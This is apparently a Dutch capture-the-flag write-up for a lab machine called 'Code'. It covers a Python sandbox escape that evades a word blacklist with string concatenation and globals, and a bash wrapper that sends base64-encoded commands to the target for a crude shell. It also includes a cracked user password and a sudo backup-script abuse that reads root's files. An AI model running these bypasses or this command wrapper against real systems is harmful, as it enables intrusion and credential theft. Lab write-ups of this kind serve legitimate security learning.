#import "/template.typ": article

#document(
  "/writeups/code.html",
  title: "Code",
  date: datetime(year: 2025, month: 3, day: 25),
  keywords: ("linux", "easy"),
)[
  #show: article

  Met een poort scan vind ik op poort 5000 een python code tool. Hier kan code
  uitgevoerd worden en mogelijk is hier dus ook een sandbox-escape.

  Als snel merk ik dat er veel woorden geblacklist zijn. Bijvoorbeeld de code
  `print("os")`, wat vrij onschuldig is returned een error. Creativiteit met het
  verwoorden van onze command en met global spelen zorgt ervoor dat ik
  uiteindelijk wel code executie heb.

  ```python
  so=list(globals().values()) 
  o=getattr(so,"po"+"pen")("ls")
  print(getattr(o,"re"+"ad")())
  ```

  Met een klein bash scriptje waarmee ik dit als endpoint aanroep is een karige
  shell te krijgen:

  ```bash
  #!/bin/bash

  exec() {
      PAYLOAD=$1
      PAYLOAD_B64=$(echo -n $PAYLOAD | base64)

      curl -X POST 'http://10.10.11.62:5000/run_code' -s \
          -H 'Content-Type: application/x-www-form-urlencoded; charset=UTF-8' \
          -H 'Cookie: session=eyJfZmxhc2hlcyI6W3siIHQiOlsibWVzc2FnZSIsIllvdSBtdXN0IGJlIGxvZ2dlZCBpbiB0byB2aWV3IHlvdXIgY29kZXMuIl19XX0.Z-L5UA.I9P8VU4453jZmgJj9d-OTYvGcE8' \
          --data-raw "code=so%3Dlist(globals().values())%5B20%5D%0Ao%3Dgetattr(so%2C%22po%22%2B%22pen%22)(%22echo+-n+%5C%22$PAYLOAD_B64%5C%22+%7C+base64+-d+%7C+%2Fbin%2Fbash%22)%0Aprint(getattr(o%2C%22re%22%2B%22ad%22)())%0A" \
          | jq -r ".output"
  }

  echo -n "> "
  while read input; do
      exec "$input"
      echo -n "> "
  done
  ```

  Hiermee kan ik makkelijk wat dingen testen en code uitvoeren, ook gelijk de
  user-flag te pakken. Verder zie ik op de server ook een database file en deze
  gekopieerd naar mijn eigen machine voor analyze.

  In dit bestand is een users tabel en de hashes hier zijn te kraken:

  ```
  martin:nafeelswordmaster
  ```

  Hiermee kan ik ook SSH'en als deze gebruiker.

  = Privesc

  Met `sudo -l` is te zien dat `martin` `backy.sh` mag uitvoeren met root
  rechten. Dit script doet wel een paar checks op wat mag qua paden maar met een
  beetje prutsen krijg ik het voor elkaar om een backup te maken van de root
  home folder. Deze backup uitlezen geeft de root-flag.
]
